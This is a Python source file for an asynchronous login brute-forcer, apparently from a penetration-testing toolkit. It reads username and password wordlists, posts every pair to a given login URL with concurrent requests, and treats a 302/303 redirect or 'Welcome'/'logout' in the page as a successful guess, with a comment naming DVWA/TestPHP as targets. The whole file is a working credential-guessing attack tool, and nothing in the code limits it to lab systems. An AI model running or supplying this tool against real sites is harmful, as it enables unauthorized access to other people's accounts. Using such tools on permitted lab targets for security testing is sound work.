import aiohttp
import asyncio
from utils.logger import log_info, log_error, log_warning

class BruteForcer:
    def __init__(self, login_url, user_param, pass_param, users_file, pass_file, threads=5):
        self.login_url = login_url
        self.user_param = user_param
        self.pass_param = pass_param
        self.users_file = users_file
        self.pass_file = pass_file
        self.threads = threads
        self.found_creds = []

    async def attempt_login(self, session, username, password):
        data = {
            self.user_param: username,
            self.pass_param: password,
            'Login': 'Login' # Common submit button name, might need adjustment
        }
        
        try:
            async with session.post(self.login_url, data=data, allow_redirects=False) as response:
                text = await response.text()
                
                # Heuristics for success
                # 1. Redirection (302) often means success
                if response.status in [302, 303]:
                    return (username, password)
                
                # 2. Content length difference (often significant)
                # (Not implemented in simple version)

                # 3. Keyword search (Welcome, Dashboard, etc - heavily site dependent)
                # For DVWA/TestPHP:
                if "Welcome" in text or "logout" in text.lower():
                     return (username, password)
                     
        except Exception:
            pass
        return None

    async def run(self):
        log_info(f"Starting Brute Force on {self.login_url}...")
        
        try:
            with open(self.users_file, 'r') as f:
                users = [line.strip() for line in f if line.strip()]
            with open(self.pass_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            log_error("Wordlists not found!")
            return []

        tasks = []
        semaphore = asyncio.Semaphore(self.threads)

        async def sem_attempt(session, u, p):
             async with semaphore:
                return await self.attempt_login(session, u, p)

        async with aiohttp.ClientSession() as session:
            for user in users:
                for password in passwords:
                    tasks.append(sem_attempt(session, user, password))
            
            results = await asyncio.gather(*tasks)

        for res in results:
            if res:
                log_info(f"Valid Credentials Found: User: {res[0]} | Pass: {res[1]}")
                self.found_creds.append(res)

        return self.found_creds
